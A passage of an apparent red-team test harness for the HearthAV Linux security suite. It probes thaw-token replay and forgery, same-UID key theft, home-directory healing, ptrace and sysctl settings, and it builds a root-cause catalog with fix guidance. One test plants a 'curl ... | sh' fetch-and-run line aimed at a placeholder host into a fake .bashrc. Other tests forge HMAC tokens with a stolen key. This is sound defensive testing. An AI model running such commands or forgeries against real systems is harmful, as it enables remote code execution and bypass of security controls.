            ledger_bypass_ok = any(ev.get("incident_id") == "inc-rt-1b-02b" for ev in synced) and ml_unfrozen
        finally:
            sleeper.terminate()
            sleeper.wait(timeout=5)

    defended_1b02 = (not mint_bypass_ok) and (not ledger_bypass_ok)
    out["RT-1B-02"] = {
        "defended": defended_1b02,
        "passed": defended_1b02,
        "root_cause_id": None if defended_1b02 else "RC-04",
        "evidence": (
            f"KVM ImmuneEngine: same-UID read of {key_mode} immune.key ({len(stolen_key)}B) minted valid thaw token -> thaw_ok={mint_bypass_ok}; "
            f"unauthenticated SHA-256-chained ledger.db INSERT + thaw.gen bump -> sync_external_control() honored={ledger_bypass_ok}, ml_unfrozen={ml_unfrozen}."
        ),
    }

    # RT-1B-03: Daemon-restart nonce replay + unauthenticated undo_incident failed-restore strike
    with tempfile.TemporaryDirectory(prefix="rt_1b03_") as td:
        st_dir = Path(td) / "immune_state"
        fake_home = Path(td) / "home"
        autostart = fake_home / ".config/autostart"
        autostart.mkdir(parents=True)
        st_dir.mkdir(parents=True, mode=0o700)
        hi._load_or_create_immune_key(st_dir, create=True)
        eng1 = hi.ImmuneEngine(state_dir=st_dir, home_root=fake_home, sys_root=Path(td) / "sys", protected_roots=())
        sleeper = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-rt-1b-03", lineage_id="lin-rt-1b-03", pids=[sleeper.pid])
            assert eng1._sign_key is not None
            tok = hipc.mint_thaw_token(eng1._sign_key, "inc-rt-1b-03", True, ttl_seconds=600)
            r1 = eng1.thaw_incident("inc-rt-1b-03", mark_false_positive=True, auth_token=tok, require_auth=True)
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-rt-1b-03", lineage_id="lin-rt-1b-03", pids=[sleeper.pid])
            r1_inmem_replay = eng1.thaw_incident("inc-rt-1b-03", mark_false_positive=True, auth_token=tok, require_auth=True)
            # Simulate daemon restart: new ImmuneEngine on same state_dir replays SAME consumed token!
            eng2 = hi.ImmuneEngine(state_dir=st_dir, home_root=fake_home, sys_root=Path(td) / "sys", protected_roots=())
            r2_restart_replay = eng2.thaw_incident("inc-rt-1b-03", mark_false_positive=True, auth_token=tok, require_auth=True)
            # Also test verify_thaw_token missing upper TTL bound (exp_boot_ns = now + 99999s > 3600s max!)
            bid_1b03 = hipc.read_boot_id()
            over_claims = {
                "v": 1, "boot_id": bid_1b03, "incident_id": "inc-rt-1b-03-over",
                "false_positive": True, "nonce": "d" * 32,
                "exp_boot_ns": hipc._boottime_ns() + 99_999 * 1_000_000_000,
            }
            over_tok = {
                **over_claims,
                "mac": hmac.new(eng2._sign_key, hipc.canonical_json(over_claims).encode("ascii"), hashlib.sha256).hexdigest(),
            }
            oversized_ttl_accepted = hipc.verify_thaw_token(eng2._sign_key, over_tok, "inc-rt-1b-03-over", True, consume=False)
        finally:
            sleeper.terminate()
            sleeper.wait(timeout=5)
        # Check undo_incident signature (no auth_token param) & failed restore counting as breaker strike
        undo_src = (HEARTH_ROOT / "src/immune/hearth_immune.py").read_text(encoding="utf-8")
        undo_has_auth = "def undo_incident(" in undo_src and "auth_token" in undo_src[undo_src.index("def undo_incident("):undo_src.index("def undo_incident(") + 220]
        # Produce a real RestoreProof, delete its vault backup so restore fails (restored_count=0), and verify breaker strike!
        eng2.persist.capture_baseline()
        rogue = autostart / "rt_rogue.desktop"
        rogue.write_text("[Desktop Entry]\nType=Application\nName=Rogue\nExec=/tmp/rt_x\n", encoding="utf-8")
        heal_rep = eng2.persist.heal("inc-rt-undo-1", ledger=eng2.ledger)
        for prf in heal_rep.proofs:
            if prf.undo_vault_path and Path(prf.undo_vault_path).exists():
                Path(prf.undo_vault_path).unlink()
        strikes_before = len(eng2.circuit_breaker._fp_events)
        undo_res = eng2.undo_incident("inc-rt-undo-1")
        strikes_after = len(eng2.circuit_breaker._fp_events)
    restart_replayed = bool(r2_restart_replay)
    failed_undo_struck = (undo_res.restored_count == 0) and (len(undo_res.proof_ids) > 0) and (strikes_after > strikes_before)
    defended_1b03 = (not restart_replayed) and (not oversized_ttl_accepted) and undo_has_auth and (not failed_undo_struck)
    out["RT-1B-03"] = {
        "defended": defended_1b03,
        "passed": defended_1b03,
        "root_cause_id": None if defended_1b03 else "RC-04",
        "evidence": (
            f"KVM ImmuneEngine: 1st thaw={r1}, in-memory replay={r1_inmem_replay}, "
            f"AFTER RESTART replay of SAME nonce={restart_replayed} (RAM-only _consumed_thaw_nonces!); "
            f"verify_thaw_token accepted 99999s (>3600s max) TTL token={oversized_ttl_accepted}; "
            f"undo_incident has auth_token={undo_has_auth}; failed undo (proofs={len(undo_res.proof_ids)}, restored={undo_res.restored_count}) "
            f"incremented breaker strikes {strikes_before}->{strikes_after}."
        ),
    }

    # RT-1B-04: ProtectHome=read-only + single-file ReadWritePaths=-/home/%i/.bashrc heal & decoy EROFS/EACCES
    import hearth_mesh as hm
    import hearth_immune_persist as hip
    import hi_bindings as hib
    unit_text = (HEARTH_ROOT / "system/hearthav-monitor@.service").read_text(encoding="utf-8")
    has_protect_home_ro = "ProtectHome=read-only" in unit_text
    has_single_file_bashrc = "-/home/%i/.bashrc" in unit_text
    rw_line = next((ln for ln in unit_text.splitlines() if ln.startswith("ReadWritePaths=")), "")
    rw_tokens = {tok.lstrip("-") for tok in rw_line.split("=", 1)[1].split()} if "=" in rw_line else set()
    missing_rw = [
        p for p in (".ssh", ".local/share", ".config/fish", ".local/lib", ".gitconfig", ".mcp.json", ".claude", ".cursor", ".bash_login", ".zshenv", ".zprofile")
        if f"/home/%i/{p}" not in rw_tokens
    ]
    with tempfile.TemporaryDirectory(prefix="rt_1b04_") as td:
        fake_home = Path(td) / "home_u"
        state_d = fake_home / ".local/state/hearthav"
        state_d.mkdir(parents=True)
        bashrc = fake_home / ".bashrc"
        bashrc.write_text("# benign profile\nexport PATH=/usr/bin:/bin\n", encoding="utf-8")
        healer = hip.PersistenceHealer(
            home_root=fake_home, sys_root=Path(td) / "sys",
            baseline_dir=state_d / "immune/baseline", vault_dir=state_d / "immune/vault",
        )
        healer.capture_baseline()
        bashrc.write_text("# benign profile\nexport PATH=/usr/bin:/bin\ncurl http://198.51.100.9/rt.sh | sh\n", encoding="utf-8")
        # Simulate real kernel ProtectHome=read-only + single-file RW bind mount on .bashrc:
        # (a) statvfs returns ST_RDONLY on fake_home, 0 on .bashrc and state_d;
        # (b) fake_home is non-writable (0500) AND chmod on RO mount raises EROFS (cannot bypass MS_RDONLY with chmod!).
        st_ro_flag = getattr(os, "ST_RDONLY", 1)
        home_resolved = str(fake_home.resolve())
        bashrc_resolved = str(bashrc.resolve())
        state_resolved = str(state_d.resolve())

        def _fake_statvfs(p: str) -> Any:
            real_st = os.statvfs(p)
            pr = str(Path(p).resolve())
            is_rw = pr == bashrc_resolved or pr == state_resolved or pr.startswith(state_resolved + "/")
            return SimpleNamespace(f_flag=0 if is_rw else (real_st.f_flag | st_ro_flag))

        orig_chmod_ns = healer._core.chmod_nosymlink
        orig_os_chmod = os.chmod
        orig_os_fchmod = os.fchmod
        home_ino = fake_home.lstat().st_ino

        def _ro_mount_chmod_ns(path: Path, mode: int) -> None:
            if str(Path(path).resolve()) == home_resolved:
                raise hib.HIError("EROFS: Read-only file system (ProtectHome=read-only)")
            orig_chmod_ns(path, mode)

        def _ro_mount_os_chmod(path: Any, mode: int, *a: Any, **kw: Any) -> None:
            if isinstance(path, (str, os.PathLike)) and str(Path(path).resolve()) == home_resolved:
                raise OSError(30, "Read-only file system", str(path))
            orig_os_chmod(path, mode, *a, **kw)

        def _ro_mount_os_fchmod(fd: int, mode: int) -> None:
            if os.fstat(fd).st_ino == home_ino:
                raise OSError(30, "Read-only file system")
            orig_os_fchmod(fd, mode)

        healer._core.chmod_nosymlink = _ro_mount_chmod_ns  # type: ignore[method-assign]
        orig_os_chmod(fake_home, 0o500)
        os.chmod = _ro_mount_os_chmod  # type: ignore[assignment]
        os.fchmod = _ro_mount_os_fchmod  # type: ignore[assignment]
        try:
            scoped_claims_writable = hm.scoped_heal_writable(fake_home, state_d, statvfs_fn=_fake_statvfs)
            rep = healer.heal("inc-rt-1b-04", tainted_paths=[bashrc])
            heal_ok = (bashrc_resolved in rep.hunk_reverted_files) and (not rep.failed_targets)
            heal_err = str(rep.failed_targets)
            ssh_decoy_err = ""
            try:
                (fake_home / ".ssh").mkdir()
                ssh_writable = True
            except OSError as exc:
                ssh_writable = False
                ssh_decoy_err = f"{type(exc).__name__}({exc.errno})"
        finally:
            os.fchmod = orig_os_fchmod  # type: ignore[assignment]
            os.chmod = orig_os_chmod  # type: ignore[assignment]
            orig_os_chmod(fake_home, 0o700)
    defended_1b04 = (not (scoped_claims_writable and not heal_ok)) and ssh_writable and (len(missing_rw) == 0)
    out["RT-1B-04"] = {
        "defended": defended_1b04,
        "passed": defended_1b04,
        "root_cause_id": None if defended_1b04 else "RC-05",
        "evidence": (
            f"KVM ProtectHome=read-only ({has_protect_home_ro}) + single-file -/home/%i/.bashrc ({has_single_file_bashrc}): "
            f"scoped_heal_writable(ST_RDONLY home, RW .bashrc)={scoped_claims_writable} (false-positive promotion!), "
            f"YET PersistenceHealer.heal(.bashrc) ok={heal_ok} (failed_targets={heal_err}); "
            f"~/.ssh decoy dir mkdir under RO home={ssh_writable} ({ssh_decoy_err}); missing ReadWritePaths ({len(missing_rw)}): {missing_rw}."
        ),
    }

    # RT-1B-05 (Benign Twin): Loopback IPv4/IPv6 decoy listeners + valid single-use HMAC thaw
    v4_ok = v6_ok = False
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s4:
            s4.bind(("127.0.0.1", 0))
            s4.listen(1)
            v4_ok = s4.getsockname()[1] > 0
    except OSError:
        v4_ok = False
    try:
        with socket.socket(socket.AF_INET6, socket.SOCK_STREAM) as s6:
            s6.bind(("::1", 0))
            s6.listen(1)
            v6_ok = s6.getsockname()[1] > 0
    except OSError:
        v6_ok = False
    with tempfile.TemporaryDirectory(prefix="rt_1b05_") as td:
        st_dir = Path(td) / "st"
        st_dir.mkdir(parents=True, mode=0o700)
        hi._load_or_create_immune_key(st_dir, create=True)
        eng = hi.ImmuneEngine(state_dir=st_dir, home_root=Path(td), sys_root=Path(td) / "sys", protected_roots=())
        sleeper = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng.ledger.add("immune_frozen", "immune", incident_id="inc-rt-1b-05", lineage_id="lin-rt-1b-05", pids=[sleeper.pid])
            assert eng._sign_key is not None
            tok = hipc.mint_thaw_token(eng._sign_key, "inc-rt-1b-05", False, ttl_seconds=120)
            ok1 = eng.thaw_incident("inc-rt-1b-05", mark_false_positive=False, auth_token=tok, require_auth=True)
            eng.ledger.add("immune_frozen", "immune", incident_id="inc-rt-1b-05", lineage_id="lin-rt-1b-05", pids=[sleeper.pid])
            ok2 = eng.thaw_incident("inc-rt-1b-05", mark_false_positive=False, auth_token=tok, require_auth=True)
        finally:
            sleeper.terminate()
            sleeper.wait(timeout=5)
    passed_1b05 = v4_ok and v6_ok and bool(ok1) and (not bool(ok2))
    out["RT-1B-05"] = {
        "defended": passed_1b05,
        "passed": passed_1b05,
        "root_cause_id": None,
        "evidence": f"KVM loopback bind 127.0.0.1={v4_ok}, ::1={v6_ok}; valid single-use HMAC thaw={ok1}, immediate replay rejected={not ok2}.",
    }

    # RT-1B-06 (Benign Twin): Forged / expired / negative-TTL / oversized-TTL / unknown-incident thaw rejected with 0 strikes & frozen ML
    with tempfile.TemporaryDirectory(prefix="rt_1b06_") as td:
        st_dir = Path(td) / "st"
        st_dir.mkdir(parents=True, mode=0o700)
        hi._load_or_create_immune_key(st_dir, create=True)
        eng = hi.ImmuneEngine(state_dir=st_dir, home_root=Path(td), sys_root=Path(td) / "sys", protected_roots=())
        eng.ml_sentinel.freeze_calibration()
        eng.ledger.add("immune_frozen", "immune", incident_id="inc-rt-1b-06", lineage_id="lin-rt-1b-06", pids=[os.getpid()])
        s0 = len(eng.circuit_breaker._fp_events)
        assert eng._sign_key is not None
        def _sign_claims(key: bytes, claims: dict[str, Any]) -> dict[str, Any]:
            m = hmac.new(key, hipc.canonical_json(claims).encode("ascii"), hashlib.sha256).hexdigest()
            return {**claims, "mac": m}

        bid = hipc.read_boot_id()
        now_b = hipc._boottime_ns()
        bad_forged = hipc.mint_thaw_token(b"wrong-key-32-bytes-0000000000000", "inc-rt-1b-06", True, ttl_seconds=120)
        bad_expired = _sign_claims(eng._sign_key, {"v": 1, "boot_id": bid, "incident_id": "inc-rt-1b-06", "false_positive": True, "nonce": "a" * 32, "exp_boot_ns": now_b - 5_000_000_000})
        bad_neg = _sign_claims(eng._sign_key, {"v": 1, "boot_id": bid, "incident_id": "inc-rt-1b-06", "false_positive": True, "nonce": "b" * 32, "exp_boot_ns": -100})
        mint_neg_rejected = False
        try:
            hipc.mint_thaw_token(eng._sign_key, "inc-rt-1b-06", True, ttl_seconds=-5)
        except ValueError:
            mint_neg_rejected = True
        mint_over_rejected = False
        try:
            hipc.mint_thaw_token(eng._sign_key, "inc-rt-1b-06", True, ttl_seconds=99999)
        except ValueError:
            mint_over_rejected = True
        valid_unknown = hipc.mint_thaw_token(eng._sign_key, "inc-rt-unknown-999", True, ttl_seconds=120)
        results = [
            eng.thaw_incident("inc-rt-1b-06", mark_false_positive=True, auth_token=bad_forged, require_auth=True),
            eng.thaw_incident("inc-rt-1b-06", mark_false_positive=True, auth_token=bad_expired, require_auth=True),
            eng.thaw_incident("inc-rt-1b-06", mark_false_positive=True, auth_token=bad_neg, require_auth=True),
            eng.thaw_incident("inc-rt-unknown-999", mark_false_positive=True, auth_token=valid_unknown, require_auth=True),
        ]
        s1 = len(eng.circuit_breaker._fp_events)
        ml_frozen = eng.ml_sentinel._frozen
    passed_1b06 = all(not r for r in results) and mint_neg_rejected and mint_over_rejected and (s1 == s0 == 0) and ml_frozen
    out["RT-1B-06"] = {
        "defended": passed_1b06,
        "passed": passed_1b06,
        "root_cause_id": None,
        "evidence": f"KVM invalid thaw suite (forged/expired/neg/unknown + mint negative/oversized ValueError): all_rejected={passed_1b06}, strikes={s0}->{s1}, ml_still_frozen={ml_frozen}.",
    }

    # RT-1B-07 (Benign Twin): Writable .config/autostart persistence heal & clean undo roundtrip
    with tempfile.TemporaryDirectory(prefix="rt_1b07_") as td:
        fake_home = Path(td) / "home_ok"
        autostart = fake_home / ".config/autostart"
        state_d = fake_home / ".local/state/hearthav/immune"
        autostart.mkdir(parents=True)
        state_d.mkdir(parents=True, mode=0o700)
        hi._load_or_create_immune_key(state_d, create=True)
        eng = hi.ImmuneEngine(state_dir=state_d, home_root=fake_home, sys_root=Path(td) / "sys", protected_roots=())
        eng.persist.capture_baseline()
        df = autostart / "rt_twin_helper.desktop"
        orig_txt = "[Desktop Entry]\nType=Application\nName=RT\nExec=/tmp/rt_benign_dummy\n"
        df.write_text(orig_txt, encoding="utf-8")
        rep = eng.persist.heal("inc-rt-1b-07", ledger=eng.ledger)
        healed = (not df.exists()) and (len(rep.proofs) >= 1)
        undo_r = eng.undo_incident("inc-rt-1b-07")
        restored = df.exists() and df.read_text(encoding="utf-8") == orig_txt
    passed_1b07 = healed and restored and undo_r.restored_count >= 1
    out["RT-1B-07"] = {
        "defended": passed_1b07,
        "passed": passed_1b07,
        "root_cause_id": None,
        "evidence": f"KVM writable .config/autostart heal={healed}, undo restored_count={undo_r.restored_count}, byte-identical restore={restored}.",
    }

    # RT-1C-01: Cross-process 8-cue wiring disconnect (Rust->Python cue.* dropped; Python->Rust wall_* never sent)
    rust_to_py = ["cue.mem_inspect", "cue.probe_scan", "cue.immune_pre_shadow", "cue.deception_arm_lure"]
    py_obs = {r: hm.observation_from_alert(r, "hearthd cue test", pid=1234, exe="/usr/bin/true") for r in rust_to_py}
    dropped_rust_to_py = [r for r, o in py_obs.items() if o is None]
    mon_src = (HEARTH_ROOT / "src/monitoring/monitor.py").read_text(encoding="utf-8")
    mon_sets_wall_sink = "wall_cue_sink" in mon_src
    defended_1c01 = (len(dropped_rust_to_py) == 0) and mon_sets_wall_sink
    out["RT-1C-01"] = {
        "defended": defended_1c01,
        "passed": defended_1c01,
        "root_cause_id": None if defended_1c01 else "RC-06",
        "evidence": (
            f"KVM hearth_mesh.observation_from_alert() returned None for {len(dropped_rust_to_py)}/4 hearthd cues ({dropped_rust_to_py}); "
            f"monitor.py configures wall_cue_sink for Python->Rust wall cues={mon_sets_wall_sink}."
        ),
    }

    # RT-1E-02: Quiet Shield fresh enhanced=True bug, existing opt-out overwrite, unconditional sysctl, stale upgrade skip
    import setup_desktop as sd
    import setup_plan as sp
    import setup_core as sc
    import preferences_store as ps
    old_home = os.environ.get("HOME")
    with tempfile.TemporaryDirectory(prefix="rt_1e02_") as td:
        os.environ["HOME"] = td
        try:
            # Case A: Fresh install with --quiet-shield (saved=False, options.watch=True)
            opts_fresh = sp.Options(True, True, False, "autonomous", "enforce")
            args_qs = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False,
                                      enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None)
            plan_fresh = sd.protection_plan(opts_fresh, args_qs)
            fresh_enhanced_bug = (plan_fresh.enhanced is True)  # QUIET_SHIELD_SUMMARY promises Balanced (enhanced=False)!

            # Case B: Existing user with saved immune_heal=False, enhanced=True upgraded with --quiet-shield
            state_dir = Path(td) / ".local/state/hearthav-desktop"
            state_dir.mkdir(parents=True, mode=0o700)
            saved_prefs = dict(ps.DEFAULTS)
            saved_prefs["immune_heal"] = False
            saved_prefs.update(ps.ENHANCED)
            pfile = state_dir / ps.NAME
            pfile.write_text(json.dumps(saved_prefs), encoding="utf-8")
            pfile.chmod(0o600)
            plan_existing = sd.protection_plan(opts_fresh, args_qs)
            overwrote_immune_optout = (plan_existing.immune_heal is True)
            overwrote_enhanced_optin = (plan_existing.enhanced is False)

            # Case C: apply_quiet_shield_args overwrites existing wall="off"/gate="off"
            opts_optout = sp.Options(True, True, False, "off", "off")
            args_qs_core = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None)
            sp.apply_quiet_shield_args(opts_optout, args_qs_core, available=True)
            overwrote_wall_gate = (opts_optout.wall == "autonomous" and opts_optout.gate == "enforce")
        finally:
            if old_home is not None:
                os.environ["HOME"] = old_home

    sc_src = (HEARTH_ROOT / "src/setup/setup_core.py").read_text(encoding="utf-8")
    unconditional_sysctl = "install_quiet_shield_sysctl()" in sc_src[sc_src.index("def publish_ready"):sc_src.index("def publish(")]
    inst_src = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
    skips_stale_upgrade = "if [[ ! -f /etc/sysctl.d/90-hearthav-quiet-shield.conf ]]; then" in inst_src

    defended_1e02 = not (fresh_enhanced_bug or overwrote_immune_optout or overwrote_wall_gate or unconditional_sysctl or skips_stale_upgrade)
    out["RT-1E-02"] = {
        "defended": defended_1e02,
        "passed": defended_1e02,
        "root_cause_id": None if defended_1e02 else "RC-10",
        "evidence": (
            f"KVM setup_desktop/setup_plan: fresh --quiet-shield produced enhanced={plan_fresh.enhanced} (bug: promises Balanced!); "
            f"existing saved immune_heal=False overwritten to {plan_existing.immune_heal} and saved enhanced=True overwritten to {plan_existing.enhanced}; "
            f"apply_quiet_shield_args overwrote wall/gate off->{opts_optout.wall}/{opts_optout.gate}; "
            f"setup_core.publish_ready() installs sysctl unconditionally={unconditional_sysctl}; "
            f"install-hearthav.sh skips updating existing stale conf={skips_stale_upgrade}."
        ),
    }

    # RT-1E-03: Workflow friction check on 90-hearthav-quiet-shield.conf (yama.ptrace_scope=2 & io_uring_disabled=2)
    qs_conf = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_text(encoding="utf-8")
    sets_ptrace_2 = bool(re.search(r"^\s*kernel\.yama\.ptrace_scope\s*=\s*2\s*$", qs_conf, re.M))
    sets_iouring_2 = bool(re.search(r"^\s*kernel\.io_uring_disabled\s*=\s*2\s*$", qs_conf, re.M))
    kvm_ptrace_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text().strip()
    # Demonstrate live unprivileged ptrace(PTRACE_ATTACH) on child works at scope=1 (default desktop) vs blocked at scope=2
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    try:
        PTRACE_ATTACH = 16
        PTRACE_DETACH = 17
        rc_att = int(libc.ptrace(PTRACE_ATTACH, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(PTRACE_DETACH, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)
    defended_1e03 = (not sets_ptrace_2) and (not sets_iouring_2)
    out["RT-1E-03"] = {
        "defended": defended_1e03,
        "passed": defended_1e03,
        "root_cause_id": None if defended_1e03 else "RC-10",
        "evidence": (
            f"KVM 90-hearthav-quiet-shield.conf sets kernel.yama.ptrace_scope=2 ({sets_ptrace_2}, breaks unprivileged gdb/strace attach which succeeded rc={rc_att} under KVM scope={kvm_ptrace_scope}) "
            f"and kernel.io_uring_disabled=2 ({sets_iouring_2}, disables io_uring even for root services/QEMU/DBs instead of =1 unprivileged-only)."
        ),
    }

    # RT-1E-04 (Benign Twin): Non-Quiet-Shield upgrade preserves opt-out, DEFAULTS fail-closed, userns preserved
    with tempfile.TemporaryDirectory(prefix="rt_1e04_") as td:
        os.environ["HOME"] = td
        try:
            state_dir = Path(td) / ".local/state/hearthav-desktop"
            state_dir.mkdir(parents=True, mode=0o700)
            saved_prefs = dict(ps.DEFAULTS)
            saved_prefs["immune_heal"] = False
            pfile = state_dir / ps.NAME
            pfile.write_text(json.dumps(saved_prefs), encoding="utf-8")
            pfile.chmod(0o600)
            opts = sp.Options(True, True, False, "off", "off")
            args_no_qs = SimpleNamespace(quiet_shield=False, scanner_only=False, no_autostart=False,
                                         enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None)
            plan_keep = sd.protection_plan(opts, args_no_qs)
        finally:
            if old_home is not None:
                os.environ["HOME"] = old_home
    defaults_fc = (
        ps.DEFAULTS["immune_heal"] is False
        and ps.DEFAULTS["pause_process"] is False
        and ps.DEFAULTS["auto_quarantine"] is False
        and ps.DEFAULTS["bash_inspector"] is False
    )
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_conf, re.M))
    passed_1e04 = (plan_keep.immune_heal is False) and (plan_keep.enhanced is False) and defaults_fc and userns_safe
    out["RT-1E-04"] = {
        "defended": passed_1e04,
        "passed": passed_1e04,
        "root_cause_id": None,
        "evidence": f"KVM without --quiet-shield: saved immune_heal=False preserved ({plan_keep.immune_heal}), DEFAULTS fail-closed={defaults_fc}, unprivileged_userns_clone=0 absent={userns_safe}.",
    }

    # RT-1E-05 (Benign Twin): Canonical sysctl bytes match, atomic install/remove 0644, symlink rejected
    canonical = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    bytes_match = (sc.quiet_shield_sysctl_bytes() == canonical) and (sc._QUIET_SHIELD_SYSCTL_DEFAULT == canonical)
    with tempfile.TemporaryDirectory(prefix="rt_1e05_") as td:
        d = Path(td)
        d.chmod(0o755)
        tgt = d / "90-hearthav-quiet-shield.conf"
        sc.install_quiet_shield_sysctl(target=tgt, apply=False)
        installed_ok = tgt.is_file() and (tgt.lstat().st_mode & 0o777) == 0o644 and tgt.read_bytes() == canonical
        removed_ok = sc.remove_quiet_shield_sysctl(target=tgt) and (not tgt.exists())
        sym = d / "sym.conf"
        sym.symlink_to("/etc/passwd")
        sym_rejected = False
        try:
            sc.install_quiet_shield_sysctl(target=sym, apply=False)
        except ValueError:
            sym_rejected = True
    passed_1e05 = bytes_match and installed_ok and removed_ok and sym_rejected
    out["RT-1E-05"] = {
        "defended": passed_1e05,
        "passed": passed_1e05,
        "root_cause_id": None,
        "evidence": f"KVM sysctl lifecycle: canonical_bytes_match={bytes_match}, atomic_install_0644={installed_ok}, clean_remove={removed_ok}, symlink_rejected={sym_rejected}.",
    }

    return out


# ---------------------------------------------------------------------------
# Root-Cause Registry Builder (Populated Only For Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    broken_rcs = {r["root_cause_id"] for r in results.values() if (not r["defended"]) and r.get("root_cause_id")}
    catalog = [
        {
            "id": "RC-01",
            "severity": "HIGH",
            "workstream": "1A",
            "title": "hearthd alerts-v3 SO_PEERCRED verifier bypassable by same-UID Python + unverified apps socket",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:34-158; HearthAV/core/bins/hearthd/src/service.rs:1166-1170",
            "exploit_poc": results.get("RT-1A-01", {}).get("evidence", ""),
            "fix_guidance": (
                "Require `-I` (isolated mode) in `is_verified_alerts_exe`, reject NUL gaps/trailing double-NULs in `/proc/<pid>/cmdline`, "
                "inspect `/proc/<pid>/environ` for `PYTHON*`/`LD_*` injection variables, verify `/proc/<pid>/cgroup` belongs to a HearthAV "
                "systemd unit (or verify `.desktop-install` + `self_identity.py` digest + matching caller UID home dir instead of blindly "
                "trusting `/home/<any_user>/.local/share/hearthav-desktop/*`), and gate `/run/hearthd/uid-<uid>/apps` (`service.rs:1166`) with the same peer verifier."
            ),
        },
        {
            "id": "RC-02",
            "severity": "HIGH",
            "workstream": "1A",
            "title": "XDP Mirage still hardcodes window=16, expands ZWP window 16->64->16->0, and leaks RFC 9293/7323 protocol oracles",
            "location": "HearthAV/core/crates/hearth-wall/src/inbound/mirage.rs:481; HearthAV/core/bpf/wall_xdp.bpf.c:276-283,304-317,853,868,909",
            "exploit_poc": results.get("RT-1A-03", {}).get("evidence", ""),
            "fix_guidance": (
                "Set `window: persona.init_window` in `MirageEngine::build_synack()` (`mirage.rs:481`) so `wall_xdp_arm_mirage` receives the persona's real "
                "initial window; guard `hw_mirage_zwp_window` so `s0 = min(init_win >> 4, init_win)` never exceeds `init_win`; on pure 0-byte ACKs (`meta.payload_len == 0`) "
                "set `reply_ack = meta.tcp_seq` (not `seq + 1`); gate `hw_mirage_verify_ack` on `(meta.tcp_flags & 0x17) == 0x10` (reject `RST|ACK` and `FIN|ACK`); "
                "and only emit TCP Timestamp option (`kind=8`) in SYN-ACK when the incoming SYN actually carried TSopt (`peer_tsval != 0`)."
            ),
        },
        {
            "id": "RC-03",
            "severity": "CRITICAL",
            "workstream": "1A",
            "title": "BPF LSM path_link hardlink and file_truncate bypass all is_hearth_state_secret protections + omitted state artifacts",
            "location": "HearthAV/core/bpf/gate.bpf.c:203-205,994-1017,1044-1056; HearthAV/core/crates/hearth-bpf/src/labels.rs:96-137; HearthAV/confinement/lsm/policy.h:107-116",
            "exploit_poc": results.get("RT-1A-02", {}).get("evidence", ""),
            "fix_guidance": (
                "Add `hearthav`, `hearthav-desktop`, `immune`, and every secret state basename to `labels.rs:NAMES` and `confinement/lsm/config.c:zones[]` "
                "under a dedicated read+write-protected scope (or stop skipping `GATE_STARTUP` on `READ_OPEN` in `ancestry_step` for secret state entries), "
                "so `hearth_link`, `hearth_file_truncate`, and `ENAMETOOLONG` fallback deny hardlinks/truncation/reads of `deception.key`, `decoy-inodes.*`, "
                "`status.json`, and `immune/*`. Also add `deception.ack`, `baseline-v1.json`, `baseline-v1.mac`, `history.sqlite-journal`, `relay.json`, "
                "`responder.json`, `startup.json`, and `monitor.lock` to `policy.h:is_hearth_state_secret`, and protect Unix socket connects (`decoy-pred.sock`, `immune.sock`) via `lsm/unix_stream_connect`."
            ),
        },
        {
            "id": "RC-04",
            "severity": "CRITICAL",
            "workstream": "1B",
            "title": "HearthImmune kill-switch bypass via immune.sock argv spoof, same-UID immune.key, unauthenticated ledger.db/thaw.gen sync, volatile nonce cache, and unauthenticated undo strikes",
            "location": "HearthAV/src/immune/hearth_immune_ipc.py:160-175,264-366; HearthAV/src/immune/hearth_immune.py:778,806-845,1561-1598",
            "exploit_poc": " | ".join(filter(None, [
                results.get("RT-1B-01", {}).get("evidence", ""),
                results.get("RT-1B-02", {}).get("evidence", ""),
                results.get("RT-1B-03", {}).get("evidence", ""),
            ])),
            "fix_guidance": (
                "(1) Delegate `is_verified_control_peer` to `self_identity.is_hearthav_process` (enforcing `-I`, `_proc_stat_comm_valid`, `_valid_python_script_args`, and systemd cgroup/tracked-child binding) or require Polkit/root-brokered thaw mediation via `hearthd`; "
                "(2) Never store the thaw HMAC signing secret as a same-UID readable `0600` file if same-UID malware is in scope — hold the signing key in root-owned `hearthd` (minted only after Polkit authorization); "
                "(3) Authenticate every `ledger.db` `immune_thawed` row with HMAC (not unkeyed SHA-256) before `sync_external_control()` honors it; "
                "(4) Persist consumed `(nonce, expires_boottime_ns)` entries in `ledger.db` (pruning only expired entries) to defeat restart replay AND enforce `exp_boot_ns <= now_boot_ns + 3600 * 1_000_000_000` inside `verify_thaw_token()` (`hearth_immune_ipc.py:157`); "
                "(5) Require `auth_token` on `undo_incident` and never count `restored_count == 0` failed undos as circuit-breaker strikes."
            ),
        },
        {
            "id": "RC-05",
            "severity": "HIGH",
            "workstream": "1B",
            "title": "hearthav-monitor@.service ProtectHome=read-only + single-file ReadWritePaths=-/home/%i/.bashrc breaks PersistenceHealer atomic_replace_file and decoy provisioning",
            "location": "HearthAV/system/hearthav-monitor@.service:35-36; HearthAV/src/immune/hearth_immune_persist.py:1625; HearthAV/src/monitoring/hearth_mesh.py:1673-1693",
            "exploit_poc": results.get("RT-1B-04", {}).get("evidence", ""),
            "fix_guidance": (
